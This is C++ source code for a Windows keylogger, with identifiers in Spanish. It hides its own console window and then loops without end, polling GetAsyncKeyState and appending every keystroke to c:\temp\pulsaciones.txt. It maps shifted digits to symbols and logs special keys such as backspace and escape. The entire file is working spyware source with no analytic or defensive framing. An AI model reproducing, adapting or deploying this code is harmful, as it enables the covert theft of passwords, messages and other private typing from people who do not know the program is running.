#include <iostream>
#include <Windows.h>
#include <WinUser.h>
#include <fstream>
#pragma comment(lib, "User32.lib")

using namespace std;

void registrar();
void background();

int main()
{
    background();
    registrar();
    return 0;
}

void background()
{
    HWND silenceWindow;
    AllocConsole();
    silenceWindow=FindWindowA("ConsoleWindowClass", NULL);
    ShowWindow(silenceWindow,0);
}

void registrar()
{
    char tecla;

    for(;;)
    {
        for(tecla=8; tecla<=222; tecla++)
        {
            if(GetAsyncKeyState(tecla) == -32767)
            {
                ofstream saveKey("c:\\temp\\pulsaciones.txt", ios::app);

                if( (tecla>64)&&(tecla<91) && !(GetAsyncKeyState(0x10)))
                {
                    tecla+=32;
                    saveKey << tecla;
                    saveKey.close();
                    break;
                }else if( (tecla>64)&&(tecla<91) )
                {
                    saveKey << tecla;
                    saveKey.close();
                    break;
                }else
                {
                    switch (tecla)
                    {
                    case 48:
                    {
                        if(GetAsyncKeyState(0x10))
                            saveKey << "=";
                        else
                            saveKey << "0";
                    }
                    break;                    
                    case 49:
                    {
                        if(GetAsyncKeyState(0x10))
                            saveKey << "!";
                        else
                            saveKey << "1";
                    }
                    break;
                    case 50:
                    {
                        if(GetAsyncKeyState(0x10))
                            saveKey << "\"";
                        else
                            saveKey << "2";
                    }
                    break;  
                    case 51:
                    {
                        if(GetAsyncKeyState(0x10))
                            saveKey << "·";
                        else
                            saveKey << "3";
                    }
                    break;     
                    case 52:
                    {
                        if(GetAsyncKeyState(0x10))
                            saveKey << "$";
                        else
                            saveKey << "4";
                    }
                    break;  
                    case 53:
                    {
                        if(GetAsyncKeyState(0x10))
                            saveKey << "%";
                        else
                            saveKey << "5";
                    }
                    break;  
                    case 54:
                    {
                        if(GetAsyncKeyState(0x10))
                            saveKey << "&";
                        else
                            saveKey << "6";
                    }
                    break;  
                    case 55:
                    {
                        if(GetAsyncKeyState(0x10))
                            saveKey << "/";
                        else
                            saveKey << "7";
                    }
                    break;  
                    case 56:
                    {
                        if(GetAsyncKeyState(0x10))
                            saveKey << "(";
                        else
                            saveKey << "8";
                    }
                    break;  
                    case 57:
                    {
                        if(GetAsyncKeyState(0x10))
                            saveKey << ")";
                        else
                            saveKey << "9";
                    }
                    break; 
                    case VK_SPACE:
                        saveKey << " ";
                    break;
                    case VK_RETURN:
                        saveKey << "\n";
                    break;
                    case VK_TAB:
                        saveKey << "    ";
                    break;
                    case VK_BACK:
                        saveKey << "<BackSpace>";
                    break;
                    case VK_ESCAPE:
                        saveKey << "<Esc>";
                    break;
                    case VK_DELETE:
                        saveKey << "<Delete>";
                    break;                                                                                                    
                    }
                }
                
            }
        }
    }
}